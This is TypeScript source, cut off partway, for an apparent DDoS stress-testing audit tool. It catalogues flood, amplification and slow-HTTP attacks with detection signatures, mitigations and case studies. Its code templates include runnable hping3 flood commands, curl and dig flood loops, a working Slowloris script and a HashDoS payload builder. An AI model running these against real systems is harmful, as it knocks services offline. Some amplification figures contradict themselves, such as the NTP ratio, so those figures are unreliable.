/**
 * SECURITI DDoS Stress Tester - Enterprise Security Audit Platform
 * Port: 3127
 * Purpose: Simulate DDoS attacks for infrastructure resilience testing (SIMULATION ONLY)
 * 
 * Features:
 * - Layer 3/4 Attacks: UDP Flood, SYN Flood, ICMP Flood, TCP Variants
 * - Amplification: DNS, NTP, SNMP, Memcached
 * - Layer 7 Attacks: HTTP Flood, Slowloris, RUDY, HTTP2 Rapid Reset
 * - Analysis & Mitigation Recommendations
 * - Historical Case Studies
 */

const PORT = 3127;

// ============== TYPE DEFINITIONS ==============

interface DDoSAttack {
  id: string;
  name: string;
  layer: 3 | 4 | 7;
  category: 'volumetric' | 'protocol' | 'application';
  difficulty: 'basic' | 'intermediate' | 'advanced';
  maxBandwidth: string;
  amplificationFactor?: number;
  description: string;
  attackMechanism: string;
  targetVulnerability: string;
  detectionSignatures: string[];
  mitigationStrategies: string[];
  codeTemplate: string;
}

interface SimulationResult {
  testId: string;
  timestamp: string;
  target: string;
  attackType: string;
  intensity: string;
  duration: number;
  metrics: {
    peakPps: number; // Packets per second
    avgPps: number;
    bandwidthGbps: number;
    totalPackets: number;
    concurrentConnections: number;
    successRate: number;
    errorRate: number;
  };
  impact: {
    availability: number;
    latencyIncrease: number;
    cpuImpact: number;
    memoryImpact: number;
  };
  findings: Array<{ type: 'INFO' | 'WARNING' | 'CRITICAL'; message: string }>;
  recommendations: string[];
}

interface CaseStudy {
  id: string;
  name: string;
  year: number;
  target: string;
  attackType: string;
  peakBandwidth: string;
  duration: string;
  impact: string;
  mitigationUsed: string[];
  lessonsLearned: string[];
}

interface MitigationConfig {
  rateLimiting: {
    enabled: boolean;
    requestsPerSecond: number;
    burstSize: number;
    windowMs: number;
  };
  waf: {
    enabled: boolean;
    rules: Array<{ name: string; action: string; priority: number }>;
  };
  cdn: {
    enabled: boolean;
    provider: string;
    cachingRules: string[];
  };
  anycast: {
    enabled: boolean;
    popCount: number;
  };
  blackhole: {
    enabled: boolean;
    triggerThreshold: string;
  };
}

// ============== ATTACK DATABASE ==============

const ddosAttacks: DDoSAttack[] = [
  // ==================== LAYER 3/4 VOLUMETRIC ATTACKS ====================
  {
    id: 'udp-flood',
    name: 'UDP Flood',
    layer: 4,
    category: 'volumetric',
    difficulty: 'basic',
    maxBandwidth: 'Up to 100+ Gbps possible',
    description: 'Flood target with UDP packets to random ports, consuming bandwidth and forcing ICMP responses',
    attackMechanism: 'Send large volumes of UDP packets to random ports on target. Target responds with ICMP "Destination Unreachable" for closed ports, consuming both inbound and outbound bandwidth.',
    targetVulnerability: 'Insufficient bandwidth capacity, weak ISP filtering, no UDP-specific rate limiting',
    detectionSignatures: [
      'Unusual spike in UDP traffic volume',
      'High packet rate from distributed sources',
      'Random destination port distribution',
      'ICMP unreachable response surge'
    ],
    mitigationStrategies: [
      'Implement UDP rate limiting at edge',
      'Deploy cloud-based DDoS scrubbing',
      'Use Anycast network to diffuse traffic',
      'Filter unnecessary UDP ports at perimeter'
    ],
    codeTemplate: `# UDP Flood Simulation (hping3)
hping3 --udp -p ++ -d 1400 -t 8 --flood TARGET_IP

# Parameters:
# --udp        : Use UDP protocol mode
# -p ++        : Increment destination port each packet
# -d 1400      : Data payload size (maximize bandwidth)
# -t 8         : Type of Service field value
# --flood      : Send packets as fast as possible (no delay)

# Detection command on target:
# tcpdump -i eth0 udp -c 100`
  },
  {
    id: 'icmp-flood',
    name: 'ICMP Flood (Ping Flood)',
    layer: 3,
    category: 'volumetric',
    difficulty: 'basic',
    maxBandwidth: 'Limited by attacker uplink',
    description: 'Overwhelm target with ICMP echo requests (ping), consuming processing and bandwidth',
    attackMechanism: 'Send massive amounts of ICMP Echo Request packets. Target must process each request, allocate resources, and generate Echo Reply responses.',
    targetVulnerability: 'No ICMP rate limiting configured, insufficient bandwidth, ICMP allowed from anywhere',
    detectionSignatures: [
      'Abnormal ICMP packet count increase',
      'Large ICMP payloads (non-standard ping)',
      'ICMP traffic from many source IPs',
      'Echo Request/Reply ratio imbalance'
    ],
    mitigationStrategies: [
      'Block or rate-limit ICMP at firewall',
      'Configure ICMP rate limits per host',
      'Drop ICMP from untrusted networks',
      'Enable ICMP filtering at ISP level'
    ],
    codeTemplate: `# Ping Flood (hping3)
hping3 -1 --flood -d 1400 TARGET_IP

# Standard ping flood:
ping -f -s 1400 TARGET_IP

# Smurf Attack variant (broadcast):
# Send ICMP to broadcast with spoofed victim IP
# All hosts respond to victim simultaneously

# Note: -f (flood) requires root privileges`
  },
  {
    id: 'smurf-attack',
    name: 'Smurf Attack (ICMP Broadcast)',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: 'Amplification: Network size dependent',
    amplificationFactor: 256,
    description: 'Exploit ICMP broadcast addresses to amplify attacks against spoofed victim',
    attackMechanism: 'Send ICMP Echo Requests to broadcast address with spoofed source IP (victim). All network hosts respond to victim simultaneously, creating amplified flood.',
    targetVulnerability: 'Network responds to broadcast pings, no BCP38 (source IP validation)',
    detectionSignatures: [
      'ICMP traffic from broadcast addresses',
      'Echo replies to single destination from many sources',
      'Amplified ICMP volume patterns'
    ],
    mitigationStrategies: [
      'Disable directed broadcast (ip directed-broadcast)',
      'Configure BCP38 filtering at edge',
      'Rate-limit ICMP responses per subnet'
    ],
    codeTemplate: `# Smurf Attack Concept (DO NOT EXECUTE)
# 1. Find amplification networks (respond to broadcast ping)
nmap -sP -PE 10.0.0.0/8 --script broadcast-ping

# 2. Attack concept:
# hping3 -1 --flood -a VICTIM_IP BROADCAST_ADDR
#
# Legacy attack - most networks now block this`
  },
  {
    id: 'fraggle-attack',
    name: 'Fraggle Attack (UDP Broadcast)',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: 'Amplification: Network size dependent',
    amplificationFactor: 256,
    description: 'UDP variant of Smurf attack using UDP echo services (port 7)',
    attackMechanism: 'Send UDP packets to broadcast address port 7 (echo) with spoofed victim IP. Responding hosts echo packets back to victim.',
    targetVulnerability: 'UDP echo service enabled, broadcast forwarding active',
    detectionSignatures: [
      'UDP traffic to/from port 7 (echo)',
      'Broadcast UDP with spoofed sources',
      'UDP amplification pattern'
    ],
    mitigationStrategies: [
      'Disable chargen/echo/discard services',
      'Block UDP port 7 at firewall',
      'Filter broadcast UDP traffic'
    ],
    codeTemplate: `# Fraggle Attack Concept
# Similar to Smurf but uses UDP echo (port 7)

# Find vulnerable networks:
nmap -sU -p 7 SUBNET

# Attack concept (SIMULATION ONLY):
# Send UDP to broadcast:7 with spoofed victim IP
# Responders echo back to victim

# Modern networks rarely vulnerable`
  },

  // ==================== PROTOCOL ATTACKS (L4) ====================
  {
    id: 'syn-flood',
    name: 'SYN Flood',
    layer: 4,
    category: 'protocol',
    difficulty: 'basic',
    maxBandwidth: 'Connection table exhaustion (not bandwidth)',
    description: 'Flood target with TCP SYN packets without completing three-way handshake',
    attackMechanism: 'Send TCP SYN packets with randomized/spoofed source IPs. Target allocates resources for each half-open connection, waiting for completion that never arrives. Backlog fills up.',
    targetVulnerability: 'Small SYN backlog queue, long timeout values (typically 60-120s), no SYN cookies enabled',
    detectionSignatures: [
      'Massive SYN_RECV connections in netstat',
      'Half-open connection accumulation',
      'SYN-to-SYN-ACK ratio heavily skewed',
      'High SYN packet rate from diverse sources'
    ],
    mitigationStrategies: [
      'Enable SYN cookies (net.ipv4.tcp_syncookies=1)',
      'Increase backlog queue size',
      'Reduce SYN-RECEIVED timeout',
      'Deploy cloud-based SYN proxy'
    ],
    codeTemplate: `# SYN Flood Simulation (hping3)
hping3 -S -p 80 --flood -d 120 TARGET_IP

# -S          : Set SYN flag only
# -p 80       : Target web server port
# --flood     : No delay between packets
# -d 120      : TCP data payload size

# With spoofed IPs (requires raw socket):
# hping3 -S -p 80 --flood --rand-source TARGET_IP

# Check half-open connections on target:
# netstat -an | grep SYN_RECV | wc -l
# ss -syn state syn-recv | wc -l`
  },
  {
    id: 'ack-flood',
    name: 'ACK Flood',
    layer: 4,
    category: 'protocol',
    difficulty: 'basic',
    maxBandwidth: 'Variable - targets stateful systems',
    description: 'Flood with ACK packets to consume stateful firewall/server resources',
    attackMechanism: 'Send TCP ACK packets without prior connection establishment. Stateful devices must search connection tables for non-existent entries, consuming CPU.',
    targetVulnerability: 'Stateful firewalls/IPS that process every ACK, expensive connection lookup operations',
    detectionSignatures: [
      'ACK packets without matching established connections',
      'High CPU usage on firewalls during attack',
      'ACK-to-SYN ratio anomaly'
    ],
    mitigationStrategies: [
      'Drop invalid ACKs at network edge',
      'Use stateless ACLs where possible',
      'Implement ACK validation rules',
      'Rate limit non-established ACKs'
    ],
    codeTemplate: `# ACK Flood (hping3)
hping3 -A -p 80 --flood TARGET_IP

# -A: Set ACK flag only
# Targets stateful inspection devices

# Combined PUSH+ACK variant:
hping3 -A -P -p 80 --flood TARGET_IP

# RST Flood variant:
hping3 -R -p 80 --flood TARGET_IP`
  },
  {
    id: 'rst-flood',
    name: 'RST Flood',
    layer: 4,
    category: 'protocol',
    difficulty: 'intermediate',
    maxBandwidth: 'Low bandwidth, high disruption',
    description: 'Send forged RST packets to terminate legitimate connections',
    attackMechanism: 'Spoof RST packets with correct sequence numbers to reset existing TCP connections. Causes service disruption by killing valid sessions.',
    targetVulnerability: 'Predictable sequence numbers, no anti-spoofing protection',
    detectionSignatures: [
      'Sudden connection resets',
      'RST packets from external sources',
      'Legitimate session termination pattern'
    ],
    mitigationStrategies: [
      'Use unpredictable sequence numbers',
      'Implement BGP prefix hijacking detection',
      'Encrypt and authenticate connections (TLS)'
    ],
    codeTemplate: `# RST Flood to kill connections
hping3 -R -p 80 --flood TARGET_IP

# -R: Set RST (Reset) flag
# Terminates existing connections

# For targeted connection killing:
# Need correct seq numbers (sniff first)`
  },
  {
    id: 'push-ack-flood',
    name: 'PUSH+ACK Flood',
    layer: 4,
    category: 'protocol',
    difficulty: 'intermediate',
    maxBandwidth: 'Variable',
    description: 'Flood with PUSH+ACK flags to force immediate data processing',
    attackMechanism: 'TCP PUSH flag tells receiver to push data to application immediately. Combined with ACK, forces buffer flush on every packet, increasing CPU load.',
    targetVulnerability: 'Servers that honor PUSH flag aggressively, inefficient buffering',
    detectionSignatures: [
      'High PUSH+ACK packet rate',
      'CPU spikes correlating with traffic',
      'Unusual flag combinations in flow data'
    ],
    mitigationStrategies: [
      'Ignore PUSH flag (modern stacks do this)',
      'Rate limit unusual flag combinations',
      'Drop packets with invalid flag states'
    ],
    codeTemplate: `# PUSH+ACK Flood
hping3 -A -P -p 80 --flood TARGET_IP

# Forces receiver to process data immediately
# Bypasses some buffering optimizations`
  },
  {
    id: 'fragmentation-attack',
    name: 'IP Fragmentation Attack',
    layer: 3,
    category: 'protocol',
    difficulty: 'advanced',
    maxBandwidth: 'Resource exhaustion potential',
    description: 'Send malformed or overlapping fragments to crash reassembly systems',
    attackMechanism: 'Send overlapping fragments (Teardrop), tiny fragments (Tiny Fragment), or incomplete fragment chains. Target crashes or hangs trying to reassemble invalid packets.',
    targetVulnerability: 'Poor fragment reassembly implementation, no fragment limits',
    detectionSignatures: [
      'Fragmented packets with overlapping offsets',
      'Incomplete fragment chains (missing last fragment)',
      'Extremely small fragment sizes (< 8 bytes)',
      'Fragment reassembly timeout floods'
    ],
    mitigationStrategies: [
      'Drop suspicious fragment patterns',
      'Set maximum fragment reassembly timeout',
      'Limit concurrent fragment chains',
      'Use modern OS with hardened IP stack'
    ],
    codeTemplate: `# Teardrop-style fragmentation
hping3 -y -d 65000 --fragmtu 1 TARGET_IP

# -y           : Split into fragments
# -d 65000     : Large payload
# --fragmtu 1  : Tiny MTU = massive fragments

# Legacy attacks: teardrop, jolt, nestea, bonk
# Most modern systems patched against these`
  },

  // ==================== AMPLIFICATION ATTACKS ====================
  {
    id: 'dns-amplification',
    name: 'DNS Amplification',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: '50-70x amplification factor typical',
    amplificationFactor: 70,
    description: 'Exploit open DNS resolvers to amplify attack traffic toward victim',
    attackMechanism: 'Send DNS queries (especially ANY/TXT records for large domains) with spoofed source IP (victim) to open resolvers. Large responses (up to 4KB) flood victim from many resolvers.',
    targetVulnerability: 'Open DNS resolvers accessible publicly, no BCP38 source validation, recursive queries enabled',
    detectionSignatures: [
      'DNS responses to queries never sent',
      'Large DNS packets (>512 bytes) to single target',
      'DNS ANY/TXT query pattern visible',
      'Response-to-request size ratio anomaly'
    ],
    mitigationStrategies: [
      'Implement BCP38 (source IP validation)',
      'Disable recursion for external clients',
      'Enable Response Rate Limiting (RRL)',
      'Restrict ANY queries or limit response size'
    ],
    codeTemplate: `# DNS Amplification (EDUCATIONAL CONCEPT)
# Query types for maximum amplification:
# - ANY record: Returns ALL records (~4KB response)
# - TXT record: Can be very large
# - DNSSEC: Adds cryptographic overhead

# Find open resolvers:
nmap -sU -p 53 --script dns-recursion SUBNET
# Or use: https://openresolverproject.org

# Amplification test (CONCEPTUAL):
dig @RESOLVER_IP ANY example.com +bufsize=4096
# 60 byte request -> ~4000 byte response = ~67x amp

# NEVER spoof source IP - ILLEGAL in most jurisdictions`
  },
  {
    id: 'ntp-amplification',
    name: 'NTP Amplification',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: '~556x amplification factor',
    amplificationFactor: 556,
    description: 'Abuse NTP monlist command for massive traffic amplification',
    attackMechanism: 'Send NTP monlist (mode 7) query with spoofed source IP. Vulnerable servers respond with list of last 600 connected clients (~1.6KB response to ~234 byte request).',
    targetVulnerability: 'NTP servers with monlist enabled (ntpd < 4.2.7), no source validation',
    detectionSignatures: [
      'NTP mode 7 (monlist) queries from unusual sources',
      'NTP traffic to non-standard destination ports',
      'Monlist response pattern visible in captures'
    ],
    mitigationStrategies: [
      'Upgrade NTP to version 4.2.7p26+ (monlist disabled by default)',
      'Add "noquery" directive in ntp.conf',
      'Rate limit NTP responses',
      'Monitor for monlist queries via NetFlow'
    ],
    codeTemplate: `# NTP Amplification Test (CHECK FOR VULNERABILITY ONLY)
# Check if NTP server has monlist enabled:
ntpdc -c monlist NTP_SERVER
# If it returns client list, SERVER IS VULNERABLE!

# Response analysis:
# Request: ~234 bytes (monlist query)
# Response: ~1.6KB (600 clients * ~6 bytes each)
# Amplification: 556x

# Fix: Upgrade ntpd or add to ntp.conf:
# disable monitor
# restrict default noquery`
  },
  {
    id: 'snmp-amplification',
    name: 'SNMP Amplification',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: '~650x amplification factor',
    amplificationFactor: 650,
    description: 'Leverage SNMP public community strings for traffic amplification',
    attackMechanism: 'Send SNMP GetBulk requests with spoofed source IP to devices using default "public" community string. Large response contains extensive system information.',
    targetVulnerability: 'SNMP with default community strings accessible, GetBulk enabled',
    detectionSignatures: [
      'SNMP traffic with public/community strings',
      'GetBulk requests from unexpected sources',
      'Large SNMP responses to single target'
    ],
    mitigationStrategies: [
      'Change default SNMP community strings',
      'Restrict SNMP access to management VLANs',
      'Disable SNMP v1/v2 (use v3 with encryption)',
      'Implement SNMP access control lists'
    ],
    codeTemplate: `# SNMP Amplification Concept
# Default community string: "public"
# Command: GetBulk (returns multiple OIDs per request)

# Find exposed SNMP:
nmap -sU -p 161 --script snmp-info SUBNET

# Vulnerability check (read-only):
snmpwalk -v2c -c public DEVICE_IP system

# Amplification calculation:
# Request: ~40 bytes (GetBulk)
# Response: Up to 26KB (multiple OIDs)
# Max amplification: ~650x`
  },
  {
    id: 'memcached-amplification',
    name: 'Memcached Amplification',
    layer: 3,
    category: 'volumetric',
    difficulty: 'intermediate',
    maxBandwidth: 'Up to 51,000x amplification!',
    amplificationFactor: 51000,
    description: 'Leverage exposed memcached servers for extreme traffic amplification',
    attackMechanism: 'Send "stats" command to publicly accessible memcached instances with spoofed source IP. Responses can be enormous (megabytes), creating devastating amplification.',
    targetVulnerability: 'Publicly accessible memcached on port 11211, no authentication, stats command enabled',
    detectionSignatures: [
      'Traffic to memcached port 11211 from internet',
      'Stats commands from unknown source IPs',
      'Unusual large UDP packets from memcached servers'
    ],
    mitigationStrategies: [
      'NEVER expose memcached to the internet',
      'Bind memcached to localhost only (127.0.0.1)',
      'Firewall rule blocking 11211 externally',
      'Require SASL authentication if remote access needed'
    ],
    codeTemplate: `# MEMCACHED AMPLIFICATION (EXTREME DANGER)
# The 2018 GitHub attack used this at 1.35 Tbps!
# Amplification: Up to 51,000x!!!

# Find exposed memcached:
nmap -p 11211 SUBNET --script memcached-info

# Vulnerability check (DO NOT ABUSE):
echo "stats" | nc MEMCACHED_IP 11211
# echo "stats settings" | nc MEMCACHED_IP 11211  # Even larger!

# CRITICAL: This can generate Tbps-scale attacks!
# Immediate fix: Firewall port 11211 from internet`
  },
  {
    id: 'ssdp-amplification',
    name: 'SSDP Amplification',
    layer: 3,
    category: 'volumetric',
    difficulty: 'basic',
    maxBandwidth: '~30x amplification factor',
    amplificationFactor: 30,
    description: 'Exploit SSDP (Simple Service Discovery Protocol) for amplification',
    attackMechanism: 'Send SSDP M-SEARCH discovery requests with spoofed source IP. IoT devices respond with service descriptions to victim.',
    targetVulnerability: 'SSDP-enabled IoT devices exposed to internet (port 1900)',
    detectionSignatures: [
      'SSDP M-SEARCH requests from single source',
      'Responses converging on non-requester IP',
      'UDP 1900 traffic patterns'
    ],
    mitigationStrategies: [
      'Block SSDP at network perimeter (UDP 1900)',
      'Segment IoT devices into isolated VLANs',
      'Disable UPnP/SSDP on edge-facing devices'
    ],
    codeTemplate: `# SSDP Amplification
# Common in IoT-based botnets

# Search for exposed SSDP:
nmap -sU -p 1900 SUBNET

# M-SEARCH request template:
M-SEARCH * HTTP/1.1
HOST:239.255.255.250:1900
MAN:"ssdp:discover"
MX:3
ST:ssdp:all

# Amplification: ~30x typical`
  },

  // ==================== LAYER 7 APPLICATION ATTACKS ====================
  {
    id: 'http-flood-get',
    name: 'HTTP GET Flood',
    layer: 7,
    category: 'application',
    difficulty: 'basic',
    maxBandwidth: 'Consumes server resources primarily',
    description: 'Flood with HTTP GET requests to exhaust web server capacity',
    attackMechanism: 'Send HTTP GET requests as fast as possible, targeting resource-intensive URLs. Each request consumes thread/process, CPU cycles, and memory.',
    targetVulnerability: 'Weak or no rate limiting, expensive uncached endpoints, thread-per-request architecture',
    detectionSignatures: [
      'Abnormal HTTP request rate per second',
      'Single URL being hit excessively',
      'Unusual User-Agent distribution',
      'Geographic origin anomaly'
    ],
    mitigationStrategies: [
      'Implement WAF rate limiting per IP/URL',
      'Cache static and semi-static content at CDN',
      'Deploy JavaScript challenge (Cloudflare-style)',
      'Use CAPTCHA for suspicious traffic patterns'
    ],
    codeTemplate: `# HTTP GET Flood Simulation
# Using Apache Bench:
ab -n 100000 -c 100 http://target.com/heavy-page.html

# Using curl loop:
for i in $(seq 1 100); do
  curl -s -o /dev/null http://target.com/api/search?q=test &
done

# Target expensive endpoints:
# - Search pages
# - Database queries
# - File downloads
# - API endpoints`
  },
  {
    id: 'http-flood-post',
    name: 'HTTP POST Flood',
    layer: 7,
    category: 'application',
    difficulty: 'intermediate',
    maxBandwidth: 'Higher impact than GET (writes to DB)',
    description: 'Flood with HTTP POST requests to exhaust application/database resources',
    attackMechanism: 'Send POST requests with payloads to form/API endpoints. Server must process body, validate input, often write to database - more expensive than GET.',
    targetVulnerability: 'No POST-specific rate limiting, expensive form processing, database writes not optimized',
    detectionSignatures: [
      'High POST request rate',
      'Login/register endpoint targeting',
      'Comment/form submission spam pattern',
      'Database connection pool exhaustion'
    ],
    mitigationStrategies: [
      'Implement stricter POST rate limiting',
      'Add CAPTCHA to form submissions',
      'Use connection pooling for database',
      'Queue heavy write operations asynchronously'
    ],
    codeTemplate: `# HTTP POST Flood
# Target login forms, comments, uploads

curl -X POST http://target.com/login \\
  -d "username=test&password=test" \\
  -H "Content-Type: application/x-www-form-urlencoded"

# Automated:
for i in $(seq 1 1000); do
  curl -X POST http://target.com/api/data \\
    -d "field1=value1&field2=value2" &
done`
  },
  {
    id: 'slowloris',
    name: 'Slowloris (Slow Headers)',
    layer: 7,
    category: 'application',
    difficulty: 'intermediate',
    maxBandwidth: 'Very low bandwidth needed (single laptop can take down server)',
    description: 'Open many partial HTTP connections to exhaust server connection pool',
    attackMechanism: 'Open HTTP connections, send partial/incomplete headers, keep connections alive by sending header lines periodically. Never completes request, holding connection slot indefinitely.',
    targetVulnerability: 'Limited connection pool (e.g., Apache thread-per-connection), long timeouts, no connection time limits',
    detectionSignatures: [
      'Many connections in READ/WRITE state',
      'Connections with incomplete HTTP headers',
      'Single IP holding hundreds of connections',
      'Slow/incomplete header transmission pattern'
    ],
    mitigationStrategies: [
      'Deploy reverse proxy (nginx) with strict timeouts',
      'Limit headers count and line length',
      'Use event-driven architecture (nginx, Node.js)',
      'Set minimum data rate requirements',
      'Implement connection time limits'
    ],
    codeTemplate: `# Slowloris Attack Implementation (Python)
import socket
import time

def slowloris(target, port=80, sockets_count=500):
    sockets = []
    
    # Open many connections
    for i in range(sockets_count):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((target, port))
        # Send partial header - never complete
        s.send(b"X-a: b\\r\\n")
        sockets.append(s)
    
    print(f"Opened {sockets_count} connections")
    
    # Keep alive - send header lines periodically
    while True:
        for s in sockets:
            try:
                s.send(b"X-c: d\\r\\n")  # Keepalive header
            except:
                sockets.remove(s)
                # Reopen connection
                new_s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                new_s.connect((target, port))
                new_s.send(b"X-a: b\\r\\n")
                sockets.append(new_s)
        time.sleep(15)

# Usage: slowloris("target.com", 80, 500)`
  },
  {
    id: 'rudy-attack',
    name: 'RUDY (R-U-Dead-Yet) / Slow POST',
    layer: 7,
    category: 'application',
    difficulty: 'intermediate',
    maxBandwidth: 'Minimal bandwidth required',
    description: 'Send HTTP POST body extremely slowly to tie up server threads',
    attackMechanism: 'Complete HTTP headers with large Content-Length, then transmit body one byte at a time with long pauses. Server holds connection waiting for complete body.',
    targetVulnerability: 'Server reads POST body into memory before processing, no upload timeout, thread blocks during body read',
    detectionSignatures: [
      'POST requests with very long duration',
      'Extremely slow data transfer rates on POST',
      'Connections stuck in REQUEST_BODY_READ state',
      'Large Content-Length with minimal data received'
    ],
    mitigationStrategies: [
      'Set aggressive POST body read timeouts',
      'Limit maximum Content-Length accepted',
      'Enforce minimum upload data rate',
      'Reject connections below speed threshold'
    ],
    codeTemplate: `# RUDY (Slow POST) Attack Concept

POST /upload HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 1000000

a=              # Start body, then...
[wait 10 seconds]
b=               # Send a bit more...
[wait 10 seconds]
c=               # Continue slowly...

# Server waits for 1MB of data
# Connection held open entire time
# Thread/process blocked until complete or timeout`
  },
  {
    id: 'http2-rapid-reset',
    name: 'HTTP/2 Rapid Reset Attack',
    layer: 7,
    category: 'application',
    difficulty: 'advanced',
    maxBandwidth: 'Extremely high request rate possible',
    description: 'Exploit HTTP/2 cancellation mechanism to overwhelm servers',
    attackMechanism: 'Open HTTP/2 connection, send many streams with HEADERS frames, immediately send RST_STREAM frames. Server allocates resources for each stream, then must clean up - the reset is faster than setup.',
    targetVulnerability: 'HTTP/2 implementation that processes RST_STREAM slower than handling new requests',
    detectionSignatures: [
      'High RST_STREAM frame rate',
      'Many short-lived HTTP/2 streams',
      'Stream ID churn pattern',
      'Connection with thousands of rapid open/close cycles'
    ],
    mitigationStrategies: [
      'Update HTTP/2 implementations (late 2023 patches)',
      'Limit streams per connection',
      'Rate limit RST_STREAM frames',
      'Implement rapid reset detection logic'
    ],
    codeTemplate: `# HTTP/2 Rapid Reset Concept
# Requires HTTP/2 client library

# Pattern:
# 1. Establish HTTP/2 connection
# 2. Send STREAM HEADERS (GET request)
# 3. Immediately send RST_STREAM (cancel)
# 4. Repeat rapidly

# The attack exploits asymmetry:
# - Server work to handle new stream: HIGH
# - Server work to process cancel: LOW
# - But cancel frees resources slower than new streams consume them

# Mitigation: Patch HTTP/2 stack
# Cloudflare/Akamai mitigations available Oct-Nov 2023`
  },
  {
    id: 'dns-query-flood',
    name: 'DNS Query Flood (Water Torture)',
    layer: 7,
    category: 'application',
    difficulty: 'basic',
    maxBandwidth: 'Exhausts DNS resolution capacity',
    description: 'Flood DNS server with random subdomain queries to prevent caching',
    attackMechanism: "Send DNS queries for random/nonexistent subdomains of a domain. Each query requires full recursive resolution (can't cache NXDOMAIN for random names).",
    targetVulnerability: 'No query rate limiting, small/no NXDOMAIN cache, recursive resolution enabled for untrusted clients',
    detectionSignatures: [
      'Very high NXDOMAIN response ratio',
      'Random subdomain query pattern',
      'Query rate significantly above baseline',
      'All queries for same domain but different subdomains'
    ],
    mitigationStrategies: [
      'Enable Response Rate Limiting (RRL)',
      'Implement NXDOMAIN caching aggressively',
      'Rate limit queries per client IP/subnet',
      'Use DNS query logging and alerting'
    ],
    codeTemplate: `# DNS Water Torture (Random Subdomain Flood)
for i in $(seq 1 10000); do
  # Random subdomains prevent caching
  dig $RANDOM.$RANDOM.attack-domain.com @DNS_SERVER &
done

# Alternative: Fixed prefix with varying suffix
for i in $(seq 1 10000); do
  dig $i.prefix.attack-domain.com @DNS_SERVER &
done

# Defense: Cache NXDOMAIN for wildcard patterns
# BIND: min-ncache-ttl setting`
  },
  {
    id: 'hashdos',
    name: 'HashDoS (Hash Collision Attack)',
    layer: 7,
    category: 'application',
    difficulty: 'advanced',
    maxBandwidth: 'Low bandwidth, extreme CPU impact',
    description: 'Exploit hash table collisions to cause O(n²) processing complexity',
    attackMechanism: 'Craft POST parameters that all hash to the same bucket in server-side hash table. Insertion and lookup become O(n²) instead of O(1), spiking CPU.',
    targetVulnerability: 'Vulnerable hash function (predictable seeds), languages/frameworks with known collision vulnerabilities',
    detectionSignatures: [
      'CPU saturation with low request count',
      'Many POST parameters with similar hashes',
      'Response time proportional to parameter count squared',
      'Parameters following collision pattern'
    ],
    mitigationStrategies: [
      'Use randomized hash function seeds per request',
      'Limit number of POST parameters accepted',
      'Use hash functions resistant to collision attacks',
      'Deploy HashDoS protection libraries/middleware'
    ],
    codeTemplate: `# HashDoS Collision Generator
# Requires pre-computed collision keys for target hash function

# Example collision keys (PHP < 5.3.9, Java HashMap, etc.)
collision_keys = [
  "4APD5M", "4APD5O", "4APD5P", "4APD5Q",
  "4APD5R", "4APD5S", "4APD5T", ...
]  # Thousands of pre-computed colliding strings

# Build malicious payload:
payload = "&".join([f"key{i}={collision_keys[i % len(collision_keys)]}" 
                     for i in range(10000)])

# Send as POST data - server CPU spikes
curl -X POST http://target.com/api/vulnerable \\
  -d "$payload"`
  }
];

// ============== HISTORICAL CASE STUDIES ==============

const caseStudies: CaseStudy[] = [
  {
    id: 'github-2018',
    name: 'GitHub DDoS Attack (Memcached Amplification)',
    year: 2018,
    target: 'GitHub.com',
    attackType: 'Memcached Amplification',
    peakBandwidth: '1.35 Tbps',
    duration: '~10 minutes',
    impact: 'Service degradation, users experienced errors and timeouts',
    mitigationUsed: [
      'Cloudflare activation (existing customer)',
      'Traffic scrubbing at edge',
      'Anycast diffusion'
    ],
    lessonsLearned: [
      'Memcached amplification can reach Tbps scale',
      'Never expose memcached to public internet',
      'Need automated DDoS response playbooks',
      'Cloud-based protection essential for major platforms'
    ]
  },
  {
    id: 'dyn-2016',
    name: 'Dyn DNS Attack (Mirai Botnet)',
    year: 2016,
    target: 'Dyn DNS (Amazon, Twitter, Netflix, Reddit affected)',
    attackType: 'DNS + SYN Flood (IoT Botnet)',
    peakBandwidth: '1.2 Tbps',
    duration: 'Multiple waves over 24 hours',
    impact: 'Major websites unavailable across US/Europe, millions affected',
    mitigationUsed: [
      'Emergency traffic filtering',
      'Blackholing specific attack vectors',
      'Coordination with ISPs for upstream filtering'
    ],
    lessonsLearned: [
      'IoT security is critical (Mirai used 100K+ infected cameras/routers)',
      'DNS infrastructure is single point of failure',
      'Need diverse DNS provider strategy',
      'Default credentials on IoT are dangerous'
    ]
  },
  {
    id: 'aws-2020',
    name: 'AWS DDoS Event (2020)',
    year: 2020,
    target: 'AWS Customer (unnamed)',
    attackType: 'CLDAP/WS-Discovery Amplification',
    peakBandwidth: '2.3 Tbps',
    duration: '3 days',
    impact: 'Specific customer targeted, AWS infrastructure absorbed most',
    mitigationUsed: [
      'AWS Shield Advanced (automatic)',
      'AWS Shield Standard (base protection)',
      'Cloudfront CDN absorption'
    ],
    lessonsLearned: [
      'New amplification vectors constantly emerging',
      'CLDAP ( Lightweight Directory Access Protocol) is dangerous',
      'Cloud providers have massive absorption capacity',
      'Layered defense (Shield + WAF + architecture) essential'
    ]
  },
  {
    id: 'cloudflare-2021',
    name: 'Cloudflare VoIP Amplification Attack',
    year: 2021,
    target: 'Cloudflare Infrastructure (customer)',
    attackType: 'Misconfigured VoIP Systems Amplification',
    peakBandwidth: '17.2 million rps (packets per second)',
    duration: 'Under 1 minute (mitigated quickly)',
    impact: 'Brief customer impact, attack absorbed by network',
    mitigationUsed: [
      'Autonomous Edge DDoS protection',
      'Real-time traffic analysis',
      'Automated mitigation rules'
    ],
    lessonsLearned: [
      'PPS (packets per second) matters as much as bandwidth',
      'VoIP systems commonly misconfigured for amplification',
      'Automated response is critical at this scale',
      'Defense depth must extend to edge locations globally'
    ]
  },
  {
    id: 'spamhaus-2013',
    name: 'Spamhaus Attack (Stophaus)',
    year: 2013,
    target: 'Spamhaus Anti-Spam Organization',
    attackType: 'DNS Amplification',
    peakBandwidth: '300 Gbps (record at time)',
    duration: 'Over a week',
    impact: 'Spamhaus service degraded, collateral damage to internet exchanges',
    mitigationUsed: [
      'Cloudflare emergency onboarding',
      'BGP anycast routing changes',
